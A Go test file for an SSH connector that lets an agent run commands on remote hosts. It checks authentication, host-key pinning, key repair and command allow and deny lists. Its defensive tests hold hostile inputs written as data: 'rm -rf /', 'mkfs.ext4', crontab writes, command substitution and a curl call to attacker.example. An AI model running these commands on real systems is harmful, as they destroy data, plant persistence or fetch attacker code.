package connectors

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"net"
	"strings"
	"testing"

	"golang.org/x/crypto/ssh"

	"github.com/Exorails/exorails/backend/internal/netguard"
)

// fakeSSHServer accepts one user with a public key or a password and runs
// "exec" requests through a tiny command table.
func fakeSSHServer(t *testing.T, authorized ssh.PublicKey) (addr string, hostFP string) {
	t.Helper()
	_, hostPriv, _ := ed25519.GenerateKey(rand.Reader)
	hostSigner, _ := ssh.NewSignerFromKey(hostPriv)
	conf := &ssh.ServerConfig{
		PublicKeyCallback: func(c ssh.ConnMetadata, key ssh.PublicKey) (*ssh.Permissions, error) {
			if c.User() == "deploy" && string(key.Marshal()) == string(authorized.Marshal()) {
				return nil, nil
			}
			return nil, fmt.Errorf("unknown key")
		},
		PasswordCallback: func(c ssh.ConnMetadata, pw []byte) (*ssh.Permissions, error) {
			if c.User() == "deploy" && string(pw) == "hunter2" {
				return nil, nil
			}
			return nil, fmt.Errorf("bad password")
		},
	}
	conf.AddHostKey(hostSigner)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			nc, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				conn, chans, reqs, err := ssh.NewServerConn(nc, conf)
				if err != nil {
					return
				}
				defer conn.Close()
				go ssh.DiscardRequests(reqs)
				for ch := range chans {
					if ch.ChannelType() != "session" {
						ch.Reject(ssh.UnknownChannelType, "")
						continue
					}
					channel, requests, _ := ch.Accept()
					go func() {
						defer channel.Close()
						for req := range requests {
							if req.Type != "exec" {
								req.Reply(false, nil)
								continue
							}
							cmd := string(req.Payload[4:])
							req.Reply(true, nil)
							out, code := fakeExec(cmd)
							channel.Write([]byte(out))
							status := make([]byte, 4)
							status[3] = byte(code)
							channel.SendRequest("exit-status", false, status)
							return
						}
					}()
				}
			}()
		}
	}()
	return ln.Addr().String(), ssh.FingerprintSHA256(hostSigner.PublicKey())
}

func fakeExec(cmd string) (string, int) {
	switch {
	case strings.HasPrefix(cmd, "uname"):
		return "Linux fake 6.1.0\n\n 10:00:00 up 3 days\n", 0
	case strings.HasPrefix(cmd, "ls -la -- "):
		return "total 0\ndrwxr-xr-x 2 deploy deploy 4096 . \n-rw-r--r-- 1 deploy deploy 12 notes.txt\n", 0
	case strings.HasPrefix(cmd, "head -c "):
		return "hello from the server\n", 0
	case strings.HasPrefix(cmd, "git status"):
		return "On branch main\n", 0
	case strings.HasPrefix(cmd, "false"):
		return "nope\n", 1
	}
	return "ran: " + cmd + "\n", 0
}

func TestSSHConnector(t *testing.T) {
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	authorized, _ := ssh.NewPublicKey(pub)
	addr, hostFP := fakeSSHServer(t, authorized)
	host, port, _ := net.SplitHostPort(addr)
	pemBlock, err := ssh.MarshalPrivateKey(priv, "")
	if err != nil {
		t.Fatal(err)
	}
	keyPEM := string(pem.EncodeToMemory(pemBlock))

	g := &netguard.Guard{AllowPrivate: true}
	c, _ := Get("ssh")
	ctx := context.Background()
	if _, err := c.Validate(Config{"host": "", "user": "deploy"}); err == nil {
		t.Fatal("host is required")
	}
	cfg, err := c.Validate(Config{"host": host, "port": port, "user": "deploy"})
	if err != nil {
		t.Fatal(err)
	}
	sess, err := c.Open(ctx, g, cfg, []byte(keyPEM))
	if err != nil {
		t.Fatalf("open with key: %v", err)
	}
	defer sess.Close()
	if fp, _ := sess.Facts()["hostKeyFingerprint"].(string); fp != hostFP {
		t.Fatalf("host key fact: %q want %q", fp, hostFP)
	}
	call := func(tool, args string) *Result {
		t.Helper()
		r, err := sess.Call(ctx, tool, json.RawMessage(args))
		if err != nil {
			t.Fatalf("%s: %v", tool, err)
		}
		return r
	}
	if r := call("run", `{"command":"git status"}`); r.IsError || !strings.Contains(r.Text, "On branch main") {
		t.Fatalf("run: %+v", r)
	}
	if r := call("run", `{"command":"false"}`); !r.IsError || !strings.Contains(r.Text, "exit code 1") {
		t.Fatalf("exit code: %+v", r)
	}
	if r := call("run", `{"command":"rm -rf /"}`); !r.IsError || !strings.Contains(r.Text, "destructive") {
		t.Fatalf("deny-list: %+v", r)
	}
	if r := call("read_file", `{"path":"/home/deploy/notes.txt"}`); r.IsError || !strings.Contains(r.Text, "hello from the server") {
		t.Fatalf("read_file: %+v", r)
	}
	if r := call("list_files", `{}`); r.IsError || !strings.Contains(r.Text, "notes.txt") {
		t.Fatalf("list_files: %+v", r)
	}
	if r := call("system_info", `{}`); r.IsError || !strings.Contains(r.Text, "Linux fake") {
		t.Fatalf("system_info: %+v", r)
	}

	// Allow-list: only listed commands, pipeline stages included.
	strict, _ := c.Validate(Config{"host": host, "port": port, "user": "deploy", "allowedCommands": "git, ls", "hostKeyFingerprint": hostFP})
	sess2, err := c.Open(ctx, g, strict, []byte(`{"password":"hunter2"}`))
	if err != nil {
		t.Fatalf("open with password + pinned host key: %v", err)
	}
	defer sess2.Close()
	if r, _ := sess2.Call(ctx, "run", json.RawMessage(`{"command":"git status | grep main"}`)); !r.IsError || !strings.Contains(r.Text, "grep") {
		t.Fatalf("allow-list must check every stage: %+v", r)
	}
	if r, _ := sess2.Call(ctx, "run", json.RawMessage(`{"command":"git status"}`)); r.IsError {
		t.Fatalf("allowed command refused: %+v", r)
	}

	// A changed host key is refused.
	pinned, _ := c.Validate(Config{"host": host, "port": port, "user": "deploy", "hostKeyFingerprint": "SHA256:not-the-right-one"})
	if _, err := c.Open(ctx, g, pinned, []byte(keyPEM)); err == nil || !strings.Contains(err.Error(), "host key") {
		t.Fatalf("host key mismatch must fail: %v", err)
	}
	// Wrong credentials are reported as authentication failures.
	if _, err := c.Open(ctx, g, cfg, []byte("wrong-password")); err == nil || !strings.Contains(err.Error(), "authentication failed") {
		t.Fatalf("expected authentication failure, got %v", err)
	}
}

// A key pasted into a single-line field loses its line breaks; the browser
// does it, and a shell here-string does it too. The content is intact, so
// the connector puts the wrapping back rather than refusing the key.
func TestRepairMangledPrivateKey(t *testing.T) {
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	block, err := ssh.MarshalPrivateKey(priv, "")
	if err != nil {
		t.Fatal(err)
	}
	original := strings.TrimSpace(string(pem.EncodeToMemory(block)))
	flat := strings.ReplaceAll(original, "\n", "")
	if _, err := ssh.ParsePrivateKey([]byte(flat)); err == nil {
		t.Fatal("the flattened key was expected to be unreadable")
	}
	if _, err := ssh.ParsePrivateKey([]byte(parseSSHSecret([]byte(flat)).PrivateKey)); err != nil {
		t.Fatalf("repaired key still unreadable: %v", err)
	}
	// A key that arrives intact is handed over untouched.
	if got := parseSSHSecret([]byte(original)).PrivateKey; strings.TrimSpace(got) != original {
		t.Fatal("an intact key must not be rewritten")
	}
	// The JSON form carries the passphrase in the vault beside the key.
	j := parseSSHSecret([]byte(`{"privateKey":"` + flat + `","passphrase":"hunter2"}`))
	if j.Passphrase != "hunter2" {
		t.Fatalf("passphrase: %q", j.Passphrase)
	}
	if _, err := ssh.ParsePrivateKey([]byte(j.PrivateKey)); err != nil {
		t.Fatalf("repaired key from JSON: %v", err)
	}
	// Something that only looks like a PEM is left alone.
	if got := repairPEM("-----BEGIN OPENSSH PRIVATE KEY----- nope -----END SOMETHING ELSE-----"); !strings.Contains(got, "nope") || strings.Contains(got, "\n") {
		t.Fatalf("mismatched markers: %q", got)
	}
}

// Neither a key nor a password is a clear refusal, not a dial attempt.
func TestSSHNeedsACredential(t *testing.T) {
	c, _ := Get("ssh")
	cfg, err := c.Validate(Config{"host": "10.0.0.5", "user": "deploy"})
	if err != nil {
		t.Fatal(err)
	}
	_, err = c.Open(context.Background(), &netguard.Guard{AllowPrivate: true}, cfg, []byte(`{}`))
	if err == nil || !strings.Contains(err.Error(), "private key or a password") {
		t.Fatalf("empty credential: %v", err)
	}
}

// The allow-list is what a customer is told confines the agent, so anything
// that runs a command it cannot see must be refused. Reading the first word
// of each pipeline stage let substitution, redirection and backgrounding
// through: `echo $(rm -rf /home)` names echo and runs rm.
func TestSSHAllowListRefusesWhatItCannotRead(t *testing.T) {
	s := &sshSession{cfg: Config{"allowedCommands": []any{"echo", "cat", "git"}}}
	for _, cmd := range []string{
		"echo $(rm -rf /home)",
		"echo `reboot`",
		"echo hi >> /etc/crontab",
		"cat secret > /tmp/exfil",
		"echo & rm -rf /home",
		"echo ${IFS}whoami",
		"cat <(curl https://attacker.example/x)",
		"git status; true$(id)",
	} {
		if err := s.allowed(cmd); err == nil {
			t.Errorf("allowed a command that escapes the list: %s", cmd)
		}
	}
	// Plain commands, including pipelines of allowed ones, still work.
	for _, cmd := range []string{
		"cat /etc/hostname",
		"git status --short",
		"cat /var/log/app.log | git hash-object --stdin",
		"echo hello && git status",
	} {
		if err := s.allowed(cmd); err != nil {
			t.Errorf("refused a plain allowed command: %s (%v)", cmd, err)
		}
	}
	// A command outside the list is still refused by name.
	if err := s.allowed("curl https://example.com"); err == nil {
		t.Error("curl is not in the list")
	}
	// The destructive deny-list now applies even when a list is set.
	if err := s.allowed("echo x && mkfs.ext4 /dev/sda1"); err == nil {
		t.Error("a destructive pattern must be refused even with an allow-list")
	}
}
